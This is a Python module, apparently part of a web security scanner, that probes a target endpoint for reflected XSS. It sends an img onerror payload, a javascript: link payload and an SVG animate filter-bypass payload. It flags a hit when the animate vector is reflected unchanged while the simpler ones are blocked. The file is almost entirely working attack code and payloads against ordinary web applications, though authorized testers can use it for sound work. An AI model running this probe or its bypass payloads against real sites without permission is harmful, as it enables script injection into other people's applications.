"""Oracle：XSS 过滤粒度探针（服务端可判定的部分）。

只验证"服务端放行了可执行向量"，不代替浏览器执行验证；真实执行需配合 cdp_hit.js。

ctx:
  url        反射端点，支持 {payload} 占位（GET）
  param      参数名（无占位时使用），默认 q
  probes     可选，覆盖默认探针
  proxy      可选

判定：animate 向量原样出现在响应中（说明属性被降级成字符串值，可运行时生效），
      且 tag/attr 探针被拦（证明过滤存在）。
"""
from __future__ import annotations

import sys
from pathlib import Path
from urllib.parse import quote

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _common import http, parse_args, write_out  # noqa: E402

PROBES = {
    "tag": "<img src=x onerror=alert(1)>",
    "attr": "<a href=javascript:alert(1)>Click me</a>",
    "animate": '<svg><a><animate attributeName=href values=javascript:alert(1) /><text>Click me</text></a>',
}


def verify(ctx: dict) -> dict:
    template = ctx.get("url", "")
    param = ctx.get("param", "q")
    probes = ctx.get("probes") or PROBES
    proxy = ctx.get("proxy")
    results = {}
    hit = None
    for name, payload in probes.items():
        url = (template.format(payload=quote(payload, safe="")) if "{payload}" in template
               else f"{template}{'&' if '?' in template else '?'}{param}={quote(payload, safe='')}")
        r = http(url, "GET", {}, "", proxy=proxy)
        raw = payload in r["text"]
        results[name] = {"status": r["status"], "reflected": raw}
        if name == "animate" and raw:
            hit = r

    blocked = any(not v["reflected"] for k, v in results.items() if k != "animate")
    ok = bool(hit) and blocked
    detail = "; ".join(f"{k}:{v['status']}{'/raw' if v['reflected'] else '/blocked'}"
                       for k, v in results.items())
    return {"ok": ok, "detail": ("过滤存在且 animate 向量放行；" + detail) if ok
            else ("未命中；" + detail),
            "request": hit["raw_request"] if hit else "",
            "response": hit["raw_response"] if hit else ""}


if __name__ == "__main__":
    data, out = parse_args()
    write_out(out, **verify(data.get("ctx", {})))
